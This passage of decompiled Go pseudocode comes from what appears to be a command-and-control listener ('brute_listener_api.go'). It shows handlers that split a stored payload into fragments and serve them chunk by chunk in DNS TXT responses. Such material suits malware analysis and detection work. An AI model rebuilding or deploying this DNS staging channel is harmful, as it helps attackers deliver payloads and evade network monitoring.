    v63[10] = v36;
    if ( dword_B89DB0 != 0 )
    {
      v37 = runtime.gcWriteBarrier2();
      *v37 = (void *)v34;
      v37[1] = (void *)v63[8];
    }
    v63[8] = v34;
    v33 = v34;
    `p_github.com/miekg/dns.A` = v54;
    v38 = v35;
    v31 = v63;
    v32 = v38;
  }
  v31[9] = v32;
  v39 = 16 * (v32 - 1);
  *(_QWORD *)(v33 + v39) = `go.itab.*dns.A,*dns.RR`;
  if ( dword_B89DB0 != 0 )
  {
    v40 = runtime.gcWriteBarrier2();
    *v40 = `p_github.com/miekg/dns.A`;
    v40[1] = *(void **)(v33 + v39 + 8);
  }
  *(_QWORD *)(v33 + v39 + 8) = `p_github.com/miekg/dns.A`;
  return (*(__int64 (__golang **)(__int64))(v59 + 80))(v61);
}


/* ---- main.handle_dnsA_requests.func1  @ ./brute_listener_api.go:2312  ---- */


/* ---- main.handle_existing_dnsTXT_requests  @ ./brute_listener_api.go:2322  ---- */
// main.handle_existing_dnsTXT_requests
void __golang main.handle_existing_dnsTXT_requests(
        __int64 a1,
        __int64 a2,
        _QWORD *a3,
        _QWORD *a4,
        void *a5,
        __int64 a6,
        __int64 a7,
        __int64 a8,
        __int64 a9)
{
  __int64 v9; // r14
  _QWORD *v10; // rax
  _QWORD *v11; // rax
  _QWORD *v12; // rax
  __int64 v13; // rax
  unsigned __int32 v14; // edx
  uint8 *v15; // rbx
  __int64 v16; // rdx
  __int64 v17; // rcx
  __int64 v18; // rdx
  __int64 *v19; // rax
  __int64 v20; // rbx
  void **v21; // r11
  `github.com/miekg/dns.TXT` *v22; // rdx
  void **v23; // r11
  _QWORD *v24; // rbx
  unsigned __int64 v25; // r8
  __int64 v26; // rax
  unsigned __int64 v27; // rbx
  __int64 v28; // rcx
  void **v29; // r11
  __int64 v30; // rcx
  void **v31; // r11
  __int64 v32; // rdx
  __int64 v33; // rax
  __int64 v34; // rax
  uint8 *v35; // rcx
  void **v36; // r11
  __int64 v37; // rbx
  __int64 v38; // rax
  uint8 *v39; // rcx
  void **v40; // r11
  void *v41; // rcx
  `github.com/miekg/dns.TXT` *v42; // rdx
  void **v43; // r11
  _QWORD *v44; // rbx
  unsigned __int64 v45; // r8
  __int64 v46; // rax
  unsigned __int64 v47; // rbx
  __int64 v48; // rcx
  void **v49; // r11
  __int64 v50; // rcx
  void **v51; // r11
  void *v52; // rcx
  `github.com/miekg/dns.TXT` *v53; // rdx
  void **v54; // r11
  _QWORD *v55; // rbx
  unsigned __int64 v56; // r8
  __int64 v57; // rax
  unsigned __int64 v58; // rbx
  __int64 v59; // rcx
  void **v60; // r11
  __int64 v61; // rcx
  void **v62; // r11
  __int64 v63; // rbx
  __int64 v64; // rbx
  __int64 v65; // rax
  __int64 v66; // rbx
  __int64 v67; // [rsp+0h] [rbp-80h]
  __int64 v68; // [rsp+18h] [rbp-68h]
  __int64 v69; // [rsp+20h] [rbp-60h]
  __int64 v70; // [rsp+28h] [rbp-58h]
  `github.com/miekg/dns.TXT` *v71; // [rsp+38h] [rbp-48h]
  `github.com/miekg/dns.TXT` *v72; // [rsp+38h] [rbp-48h]
  `github.com/miekg/dns.TXT` *v73; // [rsp+38h] [rbp-48h]
  uint8 *v74; // [rsp+40h] [rbp-40h] BYREF
  __int128 v75; // [rsp+48h] [rbp-38h] BYREF
  __int128 v76; // [rsp+58h] [rbp-28h] BYREF
  __int128 v77; // [rsp+68h] [rbp-18h]
  __int64 v78; // [rsp+88h] [rbp+8h]
  __int64 v79; // [rsp+88h] [rbp+8h]
  __int64 v80; // [rsp+90h] [rbp+10h]
  __int64 v81; // [rsp+90h] [rbp+10h]
  _QWORD *v82; // [rsp+98h] [rbp+18h]
  _QWORD *v83; // [rsp+98h] [rbp+18h]
  _QWORD *v84; // [rsp+A0h] [rbp+20h]
  _QWORD *v85; // [rsp+A0h] [rbp+20h]
  void *v86; // [rsp+A8h] [rbp+28h]
  void *v87; // [rsp+A8h] [rbp+28h]
  __int64 v88; // [rsp+B0h] [rbp+30h]
  __int64 v89; // [rsp+B0h] [rbp+30h]
  __int64 v90; // [rsp+B8h] [rbp+38h]
  __int64 v91; // [rsp+B8h] [rbp+38h]
  __int64 v92; // [rsp+C0h] [rbp+40h]
  __int64 v93; // [rsp+C0h] [rbp+40h]
  __int64 v94; // [rsp+C8h] [rbp+48h]
  __int64 v95; // [rsp+C8h] [rbp+48h]
  `[1]string` *`p_[1]string`; // 0:^70.8
  `github.com/miekg/dns.TXT` *`p_github.com/miekg/dns.TXT`; // 0:rax.8
  `struct { F uintptr; .autotmp_31 string }` *`p_struct { F uintptr; .autotmp_31 string }`; // 0:rax.8
  `struct { F uintptr; .autotmp_32 string }` *`p_struct { F uintptr; .autotmp_32 string }`; // 0:rax.8
  `github.com/miekg/dns.TXT` *v100; // 0:rax.8
  `[1]string` *v101; // 0:rax.8
  `github.com/miekg/dns.TXT` *v102; // 0:rax.8
  `[1]string` *v103; // 0:rax.8
  _2__QWORDs v104; // 0:kr00_16.16
  _2__QWORDs v105; // 0:kr10_16.16
  _2__QWORDs v106; // 0:kr20_16.16
  _2__QWORDs v107; // 0:kr30_16.16

  while ( (unsigned __int64)&v74 <= *(_QWORD *)(v9 + 16) )
  {
    v79 = a1;
    v81 = a2;
    v83 = a3;
    v85 = a4;
    v87 = a5;
    v89 = a6;
    v91 = a7;
    v93 = a8;
    v95 = a9;
    runtime.morestack_noctxt(a1);
    a1 = v79;
    a2 = v81;
    a3 = v83;
    a4 = v85;
    a5 = v87;
    a6 = v89;
    a7 = v91;
    a8 = v93;
    a9 = v95;
  }
  v84 = a4;
  v94 = a9;
  v80 = a2;
  v78 = a1;
  v88 = a6;
  v86 = a5;
  v82 = a3;
  v92 = a8;
  v90 = a7;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B89900, 0, 1) != 0 )
  {
    `sync.(*Mutex).lockSlow`(&stru_B89900);
    a7 = v90;
    a8 = v92;
  }
  v10 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59090, a7, a8);
  if ( (RTYPE *)*v10 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v10, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v11 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v10[1], "fragments", 9);
  if ( (RTYPE *)*v11 != &`RTYPE_map[int][]uint8` )
    runtime.panicdottypeE(*v11, &`RTYPE_map[int][]uint8`, &`RTYPE_interface {}`);
  v74 = (uint8 *)v11[1];
  v12 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59090, v90, v92);
  if ( (RTYPE *)*v12 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v12, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v13 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v12[1], "randnum", 7);
  if ( *(RTYPE **)v13 != &RTYPE_string )
    runtime.panicdottypeE(*(_QWORD *)v13, &RTYPE_string, &`RTYPE_interface {}`);
  v104 = strconv.ParseInt(**(_QWORD **)(v13 + 8), *(_QWORD *)(*(_QWORD *)(v13 + 8) + 8LL), 16, 64);
  v65 = v104._0;
  v66 = v104._1;
  v14 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B89900, 1);
  if ( v14 != 0 )
  {
    `sync.(*Mutex).unlockSlow`(&stru_B89900, v14);
    v65 = v104._0;
    v66 = v104._1;
  }
  if ( v66 != 0 )
  {
LABEL_50:
    v75 = 0;
    v38 = runtime.convTstring(v86, v88);
    *(_QWORD *)&v75 = &RTYPE_string;
    *((_QWORD *)&v75 + 1) = v38;
    v107 = fmt.Sprintf("DNS-TXT: Uncoupled query: %s", 28, &v75, 1, 1);
    v74 = (uint8 *)v107._0;
    `p_struct { F uintptr; .autotmp_32 string }` = (`struct { F uintptr; .autotmp_32 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_32 string }`);
    `p_struct { F uintptr; .autotmp_32 string }`->.F = (uintptr)main.handle_existing_dnsTXT_requests.func5;
    `p_struct { F uintptr; .autotmp_32 string }`->.autotmp_32.len = v107._1;
    if ( dword_B89DB0 != 0 )
    {
      v40 = runtime.gcWriteBarrier1();
      v39 = v74;
      *v40 = v74;
    }
    else
    {
      v39 = v74;
    }
    `p_struct { F uintptr; .autotmp_32 string }`->.autotmp_32.str = v39;
    runtime.newproc(`p_struct { F uintptr; .autotmp_32 string }`);
    v100 = (`github.com/miekg/dns.TXT` *)runtime.newobject(&`RTYPE_github.com/miekg/dns.TXT`);
    v100->Hdr.Name.len = v88;
    if ( dword_B89DB0 != 0 )
      *runtime.gcWriteBarrier1() = v86;
    v72 = v100;
    v100->Hdr.Name.str = (uint8 *)v86;
    v100->Hdr.Rrtype = 0x10u;
    v100->Hdr.Class = 1u;
    v100->Hdr.Ttl = 1;
    v101 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
    v41 = (void *)v84[12];
    (*v101)[0].len = v84[13];
    if ( dword_B89DB0 != 0 )
      *runtime.gcWriteBarrier1() = v41;
    (*v101)[0].str = (uint8 *)v41;
    v42 = v72;
    v72->Txt.len = 1;
    v72->Txt.cap = 1;
    if ( dword_B89DB0 != 0 )
    {
      v43 = runtime.gcWriteBarrier2();
      *v43 = v101;
      v43[1] = v72->Txt.array;
    }
    v72->Txt.array = (string *)v101;
    v44 = v82;
    v45 = v82[9] + 1LL;
    v46 = v82[8];
    if ( v82[10] < v45 )
    {
      v46 = runtime.growslice(1, &`RTYPE_github.com/miekg/dns.RR`);
      v82[10] = v48;
      if ( dword_B89DB0 != 0 )
      {
        v49 = runtime.gcWriteBarrier2();
        *v49 = (void *)v46;
        v49[1] = (void *)v82[8];
      }
      v82[8] = v46;
      v45 = v47;
      v44 = v82;
      v42 = v72;
    }
    v44[9] = v45;
    v50 = 16 * (v45 - 1);
    *(_QWORD *)(v46 + v50) = `go.itab.*dns.TXT,*dns.RR`;
    if ( dword_B89DB0 != 0 )
    {
      v51 = runtime.gcWriteBarrier2();
      *v51 = v42;
      v51[1] = *(void **)(v46 + v50 + 8);
    }
    *(_QWORD *)(v46 + v50 + 8) = v42;
    (*(void (__golang **)(__int64))(v78 + 80))(v80);
    return;
  }
  v15 = v74;
  if ( v74 != nullptr )
    v16 = *(_QWORD *)v74;
  else
    v16 = 0;
  if ( v94 != v16 )
  {
    v17 = v94 - v65;
    if ( v74 != nullptr )
      v18 = *(_QWORD *)v74;
    else
      v18 = 0;
    if ( v18 > v17 )
    {
      v69 = v94 - v65;
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B89900, 0, 1) != 0 )
      {
        `sync.(*Mutex).lockSlow`(&stru_B89900);
        v17 = v69;
        v15 = v74;
      }
      v19 = (__int64 *)runtime.mapaccess1_fast64(&`RTYPE_map[int][]uint8`, v15, v17);
      v70 = *v19;
      v67 = v19[1];
      v20 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B89900, 1);
      if ( (_DWORD)v20 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B89900, v20);
      `p_github.com/miekg/dns.TXT` = (`github.com/miekg/dns.TXT` *)runtime.newobject(&`RTYPE_github.com/miekg/dns.TXT`);
      `p_github.com/miekg/dns.TXT`->Hdr.Name.len = v88;
      if ( dword_B89DB0 != 0 )
        *runtime.gcWriteBarrier1() = v86;
      v71 = `p_github.com/miekg/dns.TXT`;
      `p_github.com/miekg/dns.TXT`->Hdr.Name.str = (uint8 *)v86;
      `p_github.com/miekg/dns.TXT`->Hdr.Rrtype = 0x10u;
      `p_github.com/miekg/dns.TXT`->Hdr.Class = 1u;
      `p_github.com/miekg/dns.TXT`->Hdr.Ttl = 1;
      `p_[1]string` = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
      v105 = runtime.slicebytetostring(0, v70, v67);
      (*`p_[1]string`)[0].len = v105._1;
      if ( dword_B89DB0 != 0 )
      {
        v21 = runtime.gcWriteBarrier2();
        *v21 = (void *)v105._0;
        v21[1] = (*`p_[1]string`)[0].str;
      }
      (*`p_[1]string`)[0].str = (uint8 *)v105._0;
      v22 = v71;
      v71->Txt.len = 1;
      v71->Txt.cap = 1;
      if ( dword_B89DB0 != 0 )
      {
        v23 = runtime.gcWriteBarrier2();
        *v23 = `p_[1]string`;
        v23[1] = v71->Txt.array;
      }
      v71->Txt.array = (string *)`p_[1]string`;
      v24 = v82;
      v25 = v82[9] + 1LL;
      v26 = v82[8];
      if ( v82[10] < v25 )
      {
        v26 = runtime.growslice(1, &`RTYPE_github.com/miekg/dns.RR`);
        v82[10] = v28;
        if ( dword_B89DB0 != 0 )
        {
          v29 = runtime.gcWriteBarrier2();
          *v29 = (void *)v26;
          v29[1] = (void *)v82[8];
        }
        v82[8] = v26;
        v25 = v27;
        v24 = v82;
        v22 = v71;
      }
      v24[9] = v25;
      v30 = 16 * (v25 - 1);
      *(_QWORD *)(v26 + v30) = `go.itab.*dns.TXT,*dns.RR`;
      if ( dword_B89DB0 != 0 )
      {
        v31 = runtime.gcWriteBarrier2();
        *v31 = v22;
        v31[1] = *(void **)(v26 + v30 + 8);
      }
      *(_QWORD *)(v26 + v30 + 8) = v22;
      if ( (*(__int64 (__golang **)(__int64))(v78 + 80))(v80) != 0 )
        runtime.newproc(off_895700);
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      if ( byte_B89829 != 0 )
      {
        if ( v74 != nullptr )
          v32 = *(_QWORD *)v74;
        else
          v32 = 0;
        v68 = v32;
        v76 = 0;
        v77 = 0;
        v33 = runtime.convT64(v69 + 1);
        *(_QWORD *)&v76 = &RTYPE_int;
        *((_QWORD *)&v76 + 1) = v33;
        v34 = runtime.convT64(v68);
        *(_QWORD *)&v77 = &RTYPE_int;
        *((_QWORD *)&v77 + 1) = v34;
        v106 = fmt.Sprintf("DNS-TXT: Sent %d/%d chunk(s)", 28, &v76, 2, 2);
        v74 = (uint8 *)v106._0;
        `p_struct { F uintptr; .autotmp_31 string }` = (`struct { F uintptr; .autotmp_31 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_31 string }`);
        `p_struct { F uintptr; .autotmp_31 string }`->.F = (uintptr)main.handle_existing_dnsTXT_requests.func4;
        `p_struct { F uintptr; .autotmp_31 string }`->.autotmp_31.len = v106._1;
        if ( dword_B89DB0 != 0 )
        {
          v36 = runtime.gcWriteBarrier1();
          v35 = v74;
          *v36 = v74;
        }
        else
        {
          v35 = v74;
        }
        `p_struct { F uintptr; .autotmp_31 string }`->.autotmp_31.str = v35;
        runtime.newproc(`p_struct { F uintptr; .autotmp_31 string }`);
      }
      v37 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v37 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v37);
      return;
    }
    goto LABEL_50;
  }
  v102 = (`github.com/miekg/dns.TXT` *)runtime.newobject(&`RTYPE_github.com/miekg/dns.TXT`);
  v102->Hdr.Name.len = v88;
  if ( dword_B89DB0 != 0 )
    *runtime.gcWriteBarrier1() = v86;
  v73 = v102;
  v102->Hdr.Name.str = (uint8 *)v86;
  v102->Hdr.Rrtype = 0x10u;
  v102->Hdr.Class = 1u;
  v102->Hdr.Ttl = 1;
  v103 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  v52 = (void *)v84[10];
  (*v103)[0].len = v84[11];
  if ( dword_B89DB0 != 0 )
    *runtime.gcWriteBarrier1() = v52;
  (*v103)[0].str = (uint8 *)v52;
  v53 = v73;
  v73->Txt.len = 1;
  v73->Txt.cap = 1;
  if ( dword_B89DB0 != 0 )
  {
    v54 = runtime.gcWriteBarrier2();
    *v54 = v103;
    v54[1] = v73->Txt.array;
  }
  v73->Txt.array = (string *)v103;
  v55 = v82;
  v56 = v82[9] + 1LL;
  v57 = v82[8];
  if ( v82[10] < v56 )
  {
    v57 = runtime.growslice(1, &`RTYPE_github.com/miekg/dns.RR`);
    v82[10] = v59;
    if ( dword_B89DB0 != 0 )
    {
      v60 = runtime.gcWriteBarrier2();
      *v60 = (void *)v57;
      v60[1] = (void *)v82[8];
    }
    v82[8] = v57;
    v56 = v58;
    v55 = v82;
    v53 = v73;
  }
  v55[9] = v56;
  v61 = 16 * (v56 - 1);
  *(_QWORD *)(v57 + v61) = `go.itab.*dns.TXT,*dns.RR`;
  if ( dword_B89DB0 != 0 )
  {
    v62 = runtime.gcWriteBarrier2();
    *v62 = v53;
    v62[1] = *(void **)(v57 + v61 + 8);
  }
  *(_QWORD *)(v57 + v61 + 8) = v53;
  if ( (*(__int64 (__golang **)(__int64))(v78 + 80))(v80) != 0 )
    runtime.newproc(off_8956F0);
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B89900, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B89900);
  runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, qword_B59090, v90, v92);
  v63 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B89900, 1);
  if ( (_DWORD)v63 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B89900, v63);
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  if ( byte_B89829 != 0 )
    runtime.newproc(off_8956F8);
  v64 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v64 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v64);
}


/* ---- main.handle_existing_dnsTXT_requests.func1  @ ./brute_listener_api.go:2337  ---- */
// main.handle_existing_dnsTXT_requests.func1
__int64 __golang main.handle_existing_dnsTXT_requests.func1(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Error writing DNS response", 26);
}


/* ---- main.handle_existing_dnsTXT_requests.func2  @ ./brute_listener_api.go:2345  ---- */
// main.handle_existing_dnsTXT_requests.func2
__int64 __golang main.handle_existing_dnsTXT_requests.func2(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"DNS-TXT: All chunks sent", 24);
}


/* ---- main.handle_existing_dnsTXT_requests.func3  @ ./brute_listener_api.go:2361  ---- */
// main.handle_existing_dnsTXT_requests.func3
__int64 __golang main.handle_existing_dnsTXT_requests.func3(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Error writing DNS response", 26);
}


/* ---- main.handle_existing_dnsTXT_requests.func4  @ ./brute_listener_api.go:2366  ---- */


/* ---- main.handle_existing_dnsTXT_requests.func5  @ ./brute_listener_api.go:2373  ---- */


/* ---- main.handle_new_dnsTXT_requests  @ ./brute_listener_api.go:2381  ---- */
// main.handle_new_dnsTXT_requests
void __golang main.handle_new_dnsTXT_requests(
        __int64 a1,
        __int64 a2,
        _QWORD *a3,
        void *a4,
        __int64 a5,
        __int64 a6,
        __int64 a7)
{
  __int64 v7; // r14
  _QWORD *v8; // rax
  _QWORD *v9; // rax
  __int64 *v10; // rcx
  __int64 v11; // rcx
  __int64 v12; // rbx
  `github.com/miekg/dns.TXT` *v13; // rdx
  void **v14; // r11
  _QWORD *v15; // rbx
  unsigned __int64 v16; // r8
  __int64 v17; // rax
  unsigned __int64 v18; // rbx
  __int64 v19; // rcx
  void **v20; // r11
  __int64 v21; // rcx
  void **v22; // r11
  __int64 v23; // rbx
  void *v24; // rax
  __int64 v25; // rbx
  __int64 v26; // [rsp+0h] [rbp-48h]
  __int64 v27; // [rsp+8h] [rbp-40h]
  void *v28; // [rsp+18h] [rbp-30h]
  `github.com/miekg/dns.TXT` *v29; // [rsp+28h] [rbp-20h]
  _QWORD v30[2]; // [rsp+30h] [rbp-18h] BYREF
  char v31; // [rsp+40h] [rbp-8h] BYREF
  __int64 v32; // [rsp+50h] [rbp+8h]
  __int64 v33; // [rsp+50h] [rbp+8h]
  __int64 v34; // [rsp+58h] [rbp+10h]
  __int64 v35; // [rsp+58h] [rbp+10h]
  _QWORD *v36; // [rsp+60h] [rbp+18h]
  _QWORD *v37; // [rsp+60h] [rbp+18h]
  void *v38; // [rsp+68h] [rbp+20h]
  void *v39; // [rsp+68h] [rbp+20h]
  __int64 v40; // [rsp+70h] [rbp+28h]
  __int64 v41; // [rsp+70h] [rbp+28h]
  __int64 v42; // [rsp+78h] [rbp+30h]
  __int64 v43; // [rsp+78h] [rbp+30h]
  __int64 v44; // [rsp+80h] [rbp+38h]
  __int64 v45; // [rsp+80h] [rbp+38h]
  `github.com/miekg/dns.TXT` *`p_github.com/miekg/dns.TXT`; // 0:rax.8
  `[1]string` *`p_[1]string`; // 0:rax.8
  `struct { F uintptr; .autotmp_14 string }` *`p_struct { F uintptr; .autotmp_14 string }`; // 0:rax.8
  _2__DWORDs v49; // 0:kr00_8.8
  _2__QWORDs v50; // 0:kr10_16.16

  while ( (unsigned __int64)&v31 <= *(_QWORD *)(v7 + 16) )
  {
    v33 = a1;
    v35 = a2;
    v37 = a3;
    v39 = a4;
    v41 = a5;
    v43 = a6;
    v45 = a7;
    runtime.morestack_noctxt(a1);
    a1 = v33;
    a2 = v35;
    a3 = v37;
    a4 = v39;
    a5 = v41;
    a6 = v43;
    a7 = v45;
  }
  v38 = a4;
  v40 = a5;
  v36 = a3;
  v32 = a1;
  v34 = a2;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B89900, 0, 1) != 0 )
  {
    v42 = a6;
    v44 = a7;
    `sync.(*Mutex).lockSlow`(&stru_B89900);
    a6 = v42;
    a7 = v44;
  }
  v8 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59090, a6, a7);
  if ( (RTYPE *)*v8 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v8, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v9 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v8[1], "fragments", 9);
  if ( (RTYPE *)*v9 != &`RTYPE_map[int][]uint8` )
    runtime.panicdottypeE(*v9, &`RTYPE_map[int][]uint8`, &`RTYPE_interface {}`);
  v10 = (__int64 *)v9[1];
  if ( v10 != nullptr )
    v11 = *v10;
  else
    v11 = 0;
  v27 = v11;
  v12 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B89900, 1);
  if ( (_DWORD)v12 != 0 )
  {
    `sync.(*Mutex).unlockSlow`(&stru_B89900, v12);
    v11 = v27;
  }
  v49 = strconv.FormatInt(v11, 10);
  LODWORD(v24) = v49._0;
  LODWORD(v25) = v49._1;
  v28 = v24;
  v26 = v25;
  `p_github.com/miekg/dns.TXT` = (`github.com/miekg/dns.TXT` *)runtime.newobject(&`RTYPE_github.com/miekg/dns.TXT`);
  `p_github.com/miekg/dns.TXT`->Hdr.Name.len = v40;
  if ( dword_B89DB0 != 0 )
    *runtime.gcWriteBarrier1() = v38;
  v29 = `p_github.com/miekg/dns.TXT`;
  `p_github.com/miekg/dns.TXT`->Hdr.Name.str = (uint8 *)v38;
  `p_github.com/miekg/dns.TXT`->Hdr.Rrtype = 0x10u;
  `p_github.com/miekg/dns.TXT`->Hdr.Class = 1u;
  `p_github.com/miekg/dns.TXT`->Hdr.Ttl = 1;
  `p_[1]string` = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*`p_[1]string`)[0].len = v26;
  if ( dword_B89DB0 != 0 )
    *runtime.gcWriteBarrier1() = v28;
  (*`p_[1]string`)[0].str = (uint8 *)v28;
  v13 = v29;
  v29->Txt.len = 1;
  v29->Txt.cap = 1;
  if ( dword_B89DB0 != 0 )
  {
    v14 = runtime.gcWriteBarrier2();
    *v14 = `p_[1]string`;
    v14[1] = v29->Txt.array;
  }
  v29->Txt.array = (string *)`p_[1]string`;
  v15 = v36;
  v16 = v36[9] + 1LL;
  v17 = v36[8];
  if ( v36[10] < v16 )
  {
    v17 = runtime.growslice(1, &`RTYPE_github.com/miekg/dns.RR`);
    v36[10] = v19;
    if ( dword_B89DB0 != 0 )
    {
      v20 = runtime.gcWriteBarrier2();
      *v20 = (void *)v17;
      v20[1] = (void *)v36[8];
    }
    v36[8] = v17;
    v16 = v18;
    v15 = v36;
    v13 = v29;
  }
  v15[9] = v16;
  v21 = 16 * (v16 - 1);
  *(_QWORD *)(v17 + v21) = `go.itab.*dns.TXT,*dns.RR`;
  if ( dword_B89DB0 != 0 )
  {
    v22 = runtime.gcWriteBarrier2();
    *v22 = v13;
    v22[1] = *(void **)(v17 + v21 + 8);
  }
  *(_QWORD *)(v17 + v21 + 8) = v13;
  if ( (*(__int64 (__golang **)(__int64))(v32 + 80))(v34) != 0 )
    runtime.newproc(&off_895718);
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  if ( byte_B89829 != 0 )
  {
    v30[0] = &RTYPE_int;
    v30[1] = runtime.convT64(v27);
    v50 = fmt.Sprintf("DNS-TXT: Sending %d chunk(s)", 28, v30, 1, 1);
    `p_struct { F uintptr; .autotmp_14 string }` = (`struct { F uintptr; .autotmp_14 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_14 string }`);
    `p_struct { F uintptr; .autotmp_14 string }`->.F = (uintptr)main.handle_new_dnsTXT_requests.func2;
    `p_struct { F uintptr; .autotmp_14 string }`->.autotmp_14.len = v50._1;
    if ( dword_B89DB0 != 0 )
      *runtime.gcWriteBarrier1() = (void *)v50._0;
    `p_struct { F uintptr; .autotmp_14 string }`->.autotmp_14.str = (uint8 *)v50._0;
    runtime.newproc(`p_struct { F uintptr; .autotmp_14 string }`);
  }
  v23 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v23 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v23);
}


/* ---- main.handle_new_dnsTXT_requests.func1  @ ./brute_listener_api.go:2392  ---- */
// main.handle_new_dnsTXT_requests.func1
__int64 __golang main.handle_new_dnsTXT_requests.func1(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Error writing DNS response", 26);
}


/* ---- main.handle_new_dnsTXT_requests.func2  @ ./brute_listener_api.go:2396  ---- */


/* ---- main.handle_dnsTXT_requests  @ ./brute_listener_api.go:2401  ---- */
// main.handle_dnsTXT_requests
void __golang main.handle_dnsTXT_requests(
        __int64 a1,
        __int64 a2,
        _QWORD *a3,
        _QWORD *a4,
        void *a5,
        __int64 a6,
        __int64 a7,
        __int64 a8)
{
  __int64 v8; // r14
  __int64 v9; // rsi
  __int64 v10; // rax
  __int64 v11; // rbx
  __int64 v12; // rdi
  __int64 v13; // rcx
  unsigned __int32 v14; // edx
  unsigned __int32 v15; // edx
  __int64 v16; // rax
  uint8 *v17; // rcx
  void **v18; // r11
  void *v19; // rcx
  `github.com/miekg/dns.TXT` *v20; // rdx
  void **v21; // r11
  _QWORD *v22; // rbx
  unsigned __int64 v23; // r8
  __int64 v24; // rax
  unsigned __int64 v25; // rbx
  __int64 v26; // rcx
  void **v27; // r11
  __int64 v28; // rcx
  void **v29; // r11
  char v30; // bl
  char v31; // bl
  char v32; // [rsp+0h] [rbp-62h]
  char v33; // [rsp+1h] [rbp-61h]
  __int64 v34; // [rsp+2h] [rbp-60h]
  __int64 v35; // [rsp+Ah] [rbp-58h]
  __int64 v36; // [rsp+12h] [rbp-50h]
  __int64 v37; // [rsp+22h] [rbp-40h]
  __int64 v38; // [rsp+2Ah] [rbp-38h]
  __int64 v39; // [rsp+32h] [rbp-30h] BYREF
